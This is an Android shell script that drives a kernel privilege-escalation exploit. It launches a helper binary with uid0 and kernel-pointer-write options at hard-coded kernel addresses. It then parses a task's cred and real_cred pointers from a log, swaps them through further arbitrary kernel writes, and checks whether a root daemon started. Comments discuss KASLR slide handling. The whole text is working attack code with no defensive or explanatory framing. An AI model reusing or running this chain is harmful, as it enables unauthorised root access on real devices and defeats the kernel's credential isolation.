#!/system/bin/sh
# Chain without the (dangerous) cred-read trigger: the donor cred is passed as a
# *static* address (the tool adds the KASLR slide itself) and the task-side
# address comes straight out of the keeper's own log, so no 64-bit shell math.
NS=y7sc
D=/data/local/tmp
cd $D || exit 1
rm -f c2.log
setprop debug.$NS.cmd -
setprop debug.$NS.meta -
setprop debug.$NS.daemon -
nohup ./g4y7s_w32 --keeper --uid0 --ns $NS --act --fork-after 6000 \
      --wptr 0xffffff8009dfc250 0xffffff8009eaa630 --log $D/c2.log \
      >/dev/null 2>&1 &
i=0
while [ $i -lt 20 ]; do
    sleep 5
    i=$((i + 1))
    grep -q 'tasks.tail' c2.log && break
done
line=$(grep 'real_cred=' c2.log | tail -1)
echo "plan: $line"
rc=$(echo "$line" | sed -n 's/.*real_cred=\(0x[0-9a-f]*\).*/\1/p')
cr=$(echo "$line" | sed -n 's/.*cred=\(0x[0-9a-f]*\).*/\1/p')
echo "real_cred=$rc cred=$cr"
for L in "$cr" "$rc"; do
    [ -z "$L" ] && continue
    echo "== swap at $L"
    ./g4y7s_w32 --wptr 0xffffff8009e0bfb8 "$L" --rawl 2>&1 | grep -E 'trigger rc' | tail -1
    sleep 3
    d=$(getprop debug.$NS.daemon)
    echo "daemon=$d"
    [ "$d" = "i7rootd" ] && { echo "OK rootd via $L"; break; }
done
tail -2 c2.log
